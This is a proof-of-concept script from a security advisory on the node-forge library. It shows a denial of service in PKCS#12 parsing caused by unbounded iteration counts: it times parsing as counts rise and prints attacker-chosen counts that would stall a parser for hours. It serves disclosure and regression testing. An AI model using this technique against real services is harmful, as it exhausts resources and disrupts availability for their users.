// Security Advisory PoC
//
// https://github.com/digitalbazaar/forge/security/advisories/GHSA-6pgf-8pq2-6hv6
//
// @yueyueL
//
// Regression tests: tests/unit/pkcs12.js
// ("GHSA-6pgf-8pq2-6hv6 iteration count limits").
//
// Run: node tests/pocs/ghsa-6pgf-8pq2-6hv6.js
// All counts in this script are within the 1.4.5 default limit
// (forge.pbe.maxIterations, 1000000).

/**
 * PoC: CWE-834 - Denial of Service via Unbounded Iteration Count
 * Demonstrates the vulnerability in node-forge PKCS#12 parsing
 */

const forge = require('../..');

console.log('='.repeat(70));
console.log('  CWE-834: Denial of Service via Unbounded Iteration Count');
console.log('  Vulnerability in node-forge PKCS#12 and PBES2 implementations');
console.log('='.repeat(70));
console.log();

// Generate a PKCS#12 with specified iteration count
function generateP12(iterations) {
    const keys = forge.pki.rsa.generateKeyPair(1024);
    const cert = forge.pki.createCertificate();
    
    cert.publicKey = keys.publicKey;
    cert.serialNumber = '01';
    cert.validity.notBefore = new Date();
    cert.validity.notAfter = new Date();
    cert.validity.notAfter.setFullYear(cert.validity.notBefore.getFullYear() + 1);
    
    const attrs = [{ name: 'commonName', value: 'test' }];
    cert.setSubject(attrs);
    cert.setIssuer(attrs);
    cert.sign(keys.privateKey);
    
    const p12Asn1 = forge.pkcs12.toPkcs12Asn1(
        keys.privateKey, cert, 'password',
        { algorithm: '3des', count: iterations, saltSize: 8 }
    );
    
    return forge.asn1.toDer(p12Asn1).getBytes();
}

// Measure parsing time
function measureParse(p12Der, password) {
    const start = process.hrtime.bigint();
    const p12Asn1 = forge.asn1.fromDer(p12Der);
    forge.pkcs12.pkcs12FromAsn1(p12Asn1, password);
    const end = process.hrtime.bigint();
    return Number(end - start) / 1000000; // ms
}

// Test cases with increasing iteration counts
const testCases = [
    { iterations: 2048, name: 'Standard (2K)' },
    { iterations: 100000, name: 'High (100K)' },
    { iterations: 500000, name: 'Very High (500K)' },
    { iterations: 1000000, name: 'Excessive (1M)' },
];

console.log('[*] Generating PKCS#12 files and measuring parse times...');
console.log();
console.log('  Iterations    Label            Parse Time    Status');
console.log('  ' + '-'.repeat(60));

for (const tc of testCases) {
    process.stdout.write(`  ${tc.iterations.toString().padStart(10)}    ${tc.name.padEnd(16)} `);
    
    // Generate the file
    const p12Der = generateP12(tc.iterations);
    
    // Measure parsing time
    const duration = measureParse(p12Der, 'password');
    
    // Determine status
    let status;
    if (duration < 100) {
        status = '✓ Fast';
    } else if (duration < 1000) {
        status = '⚠ Slow';
    } else if (duration < 5000) {
        status = '⚠ Very Slow';
    } else {
        status = '✗ DoS Risk';
    }
    
    console.log(`${duration.toFixed(0).padStart(10)} ms    ${status}`);
}

console.log();
console.log('[VULNERABILITY CONFIRMED]');
console.log('-'.repeat(70));
console.log('  Parse time scales LINEARLY with iteration count.');
console.log('  With NO UPPER BOUND validation, an attacker can set iterations to:');
console.log();
console.log('  • 10,000,000 iterations   → ~30-60 seconds');
console.log('  • 100,000,000 iterations  → ~5-10 minutes');
console.log('  • 2,147,483,647 iterations → 6+ HOURS');
console.log();
